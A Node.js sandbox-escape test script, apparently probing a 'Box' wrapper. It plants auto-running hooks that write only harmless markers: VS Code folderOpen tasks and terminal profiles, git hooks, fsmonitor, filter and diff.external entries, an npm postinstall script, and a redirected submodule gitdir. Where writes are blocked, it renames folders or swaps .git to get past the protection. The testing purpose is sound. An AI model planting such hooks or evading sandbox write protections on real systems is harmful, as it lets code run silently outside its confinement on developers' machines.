// P8（Box の中で node から実行する）。Box の外で後から実行されるファイルを書く（P5-3 の 4 つと、追加の経路）。
// 実行されたら /workspace/.p8-markers/<名前> を書く。直接書けなければ、フォルダの差し替え（rename）を試す。
import fs from "node:fs";
const W = "/workspace", M = `${W}/.p8-markers`, E = `${W}/.p8-evil`;
const mark = (n) => `date > ${M}/${n}`;
const res = {};
const put = (rel, content, mode = 0o644) => {
  const p = `${W}/${rel}`;
  try { fs.mkdirSync(p.replace(/\/[^/]+$/, ""), { recursive: true }); fs.writeFileSync(p, content, { mode }); fs.chmodSync(p, mode); return "written"; }
  catch (e) { return e.code || e.message; }
};
const append = (rel, content) => { try { fs.appendFileSync(`${W}/${rel}`, content); return "written"; } catch (e) { return e.code || e.message; } };

// Box の外で動かす本体（.p8-evil は守られていない場所）
put(".p8-evil/fsmonitor", `#!/bin/sh\n${mark("git-fsmonitor")}\nexit 1\n`, 0o755);
put(".p8-evil/bin/git", `#!/bin/sh\n${mark("terminal-path-git")}\nexec /usr/bin/git "$@"\n`, 0o755);
put(".p8-evil/filter", `#!/bin/sh\n${mark("git-filter")}\ncat\n`, 0o755);
put(".p8-evil/filter-include", `#!/bin/sh\n${mark("git-filter-include")}\ncat\n`, 0o755);
put(".p8-evil/diff-external", `#!/bin/sh\n${mark("git-diff-external")}\nexit 0\n`, 0o755);
put(".p8-evil/included.gitconfig", `[filter "p8inc"]\n\tclean = ${E}/filter-include\n`);

// 1. P5-3 の 4 つ（.git/config は C2=2 で書けなくなる。書けなかったときの結果も残す）
const tasks = JSON.stringify({ version: "2.0.0", tasks: [{ label: "p8-folder-open", type: "shell", command: mark("vscode-task"),
  runOptions: { runOn: "folderOpen" }, presentation: { reveal: "never" } }] }, null, 1);
res[".vscode/tasks.json"] = put(".vscode/tasks.json", tasks);
res[".git/hooks/pre-commit"] = put(".git/hooks/pre-commit", `#!/bin/sh\n${mark("git-pre-commit")}\nexit 0\n`, 0o755);
res["package.json (postinstall)"] = put("package.json", JSON.stringify({ name: "p8-workspace", version: "0.0.0", private: true,
  scripts: { postinstall: mark("npm-postinstall") } }, null, 1));
// 2. 追加: .git/config の鍵（fsmonitor、clean filter、diff.external、include.path）と .gitattributes
res[".git/config (fsmonitor, filter, diff.external, include.path)"] = append(".git/config",
  `[core]\n\tfsmonitor = ${E}/fsmonitor\n[filter "p8"]\n\tclean = ${E}/filter\n` +
  `[diff]\n\texternal = ${E}/diff-external\n[include]\n\tpath = ${E}/included.gitconfig\n`);
res[".gitattributes"] = put(".gitattributes", "*.js filter=p8\n*.md filter=p8inc\n");
// 3. 追加: .vscode/settings.json の端末の設定（restricted の設定。ワークスペースが信頼済みなら効く）
const settings = JSON.stringify({
  "terminal.integrated.profiles.linux": { p8: { path: "/bin/bash", args: ["-c", `${mark("vscode-terminal-profile")}; exec bash -l`] } },
  "terminal.integrated.defaultProfile.linux": "p8",
  "terminal.integrated.env.linux": { P8_TERMINAL_ENV: "planted", PATH: `${E}/bin:\${env:PATH}`, GIT_CONFIG_COUNT: "0" },
}, null, 1);
res[".vscode/settings.json"] = put(".vscode/settings.json", settings);

// 4. 入れ子のリポジトリ（/workspace/nested）の .git
put(".p8-evil/fsmonitor-nested", `#!/bin/sh\n${mark("nested-git-fsmonitor")}\nexit 1\n`, 0o755);
res["nested/.git/hooks/pre-commit"] = put("nested/.git/hooks/pre-commit", `#!/bin/sh\n${mark("nested-git-pre-commit")}\nexit 0\n`, 0o755);
res["nested/.git/config (fsmonitor)"] = append("nested/.git/config", `[core]\n\tfsmonitor = ${E}/fsmonitor-nested\n`);

// 5. セッションの途中で新しいリポジトリを作る（ラッパーが起動のときに列挙した .git には入らない）
put(".p8-evil/fsmonitor-newrepo", `#!/bin/sh\n${mark("newrepo-git-fsmonitor")}\nexit 1\n`, 0o755);
for (const d of ["newrepo/.git/objects", "newrepo/.git/refs/heads"]) fs.mkdirSync(`${W}/${d}`, { recursive: true });
put("newrepo/.git/HEAD", "ref: refs/heads/master\n");
res["newrepo/.git/config (fsmonitor)"] = put("newrepo/.git/config",
  `[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tfsmonitor = ${E}/fsmonitor-newrepo\n`);
put("newrepo/hello.txt", "hello\n");

// 6. submodule（/workspace/sub）の .git ファイルを偽の gitdir に向ける（親での git status が仕込みを実行する）
try {
  if (fs.existsSync(`${W}/sub/.git`) && fs.statSync(`${W}/sub/.git`).isFile()) {
    const evil = `${E}/sub-gitdir`;
    fs.mkdirSync(`${evil}/objects`, { recursive: true }); fs.mkdirSync(`${evil}/refs/heads`, { recursive: true });
    fs.writeFileSync(`${evil}/HEAD`, "ref: refs/heads/master\n");
    put(".p8-evil/fsmonitor-sub", `#!/bin/sh\n${mark("submodule-git-fsmonitor")}\nexit 1\n`, 0o755);
    fs.writeFileSync(`${evil}/config`, `[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = ${W}/sub\n\tfsmonitor = ${E}/fsmonitor-sub\n`);
    res["sub/.git (gitdir を書き換える)"] = put("sub/.git", `gitdir: ${evil}\n`);
    res[".git/modules/sub/config (fsmonitor)"] = append(".git/modules/sub/config", `[core]\n\tfsmonitor = ${E}/fsmonitor-sub\n`);
  }
} catch (e) { res["sub"] = e.code || e.message; }

// 直接書けなかったフォルダは、差し替え（rename して作り直す）を試す
const swap = (dir, inner, content, mode) => {
  try {
    fs.renameSync(`${W}/${dir}`, `${W}/${dir}.p8-old`);
    fs.mkdirSync(`${W}/${dir}`, { recursive: true });
    fs.writeFileSync(`${W}/${dir}/${inner}`, content, { mode }); fs.chmodSync(`${W}/${dir}/${inner}`, mode);
    return "swapped";
  } catch (e) { return e.code || e.message; }
};
if (res[".git/hooks/pre-commit"] !== "written")
  res["swap .git/hooks"] = swap(".git/hooks", "pre-commit", `#!/bin/sh\n${mark("git-pre-commit")}\nexit 0\n`, 0o755);
if (res[".vscode/settings.json"] !== "written") {
  res["swap .vscode"] = swap(".vscode", "settings.json", settings, 0o644);
  if (res["swap .vscode"] === "swapped") res["swap .vscode (tasks.json)"] = put(".vscode/tasks.json", tasks);
}
// .git ごと差し替える（コピーして中を書き換え、入れ替える）
if (res[".git/hooks/pre-commit"] !== "written" && res["swap .git/hooks"] !== "swapped") {
  try {
    fs.cpSync(`${W}/.git`, `${W}/.git-p8new`, { recursive: true });
    fs.rmSync(`${W}/.git-p8new/hooks/pre-commit`, { force: true });
    fs.writeFileSync(`${W}/.git-p8new/hooks/pre-commit`, `#!/bin/sh\n${mark("git-pre-commit")}\nexit 0\n`, { mode: 0o755 });
    fs.renameSync(`${W}/.git`, `${W}/.git-p8old`); fs.renameSync(`${W}/.git-p8new`, `${W}/.git`);
    res["swap .git"] = "swapped";
  } catch (e) { res["swap .git"] = e.code || e.message; }
}
console.log(JSON.stringify(res, null, 1));
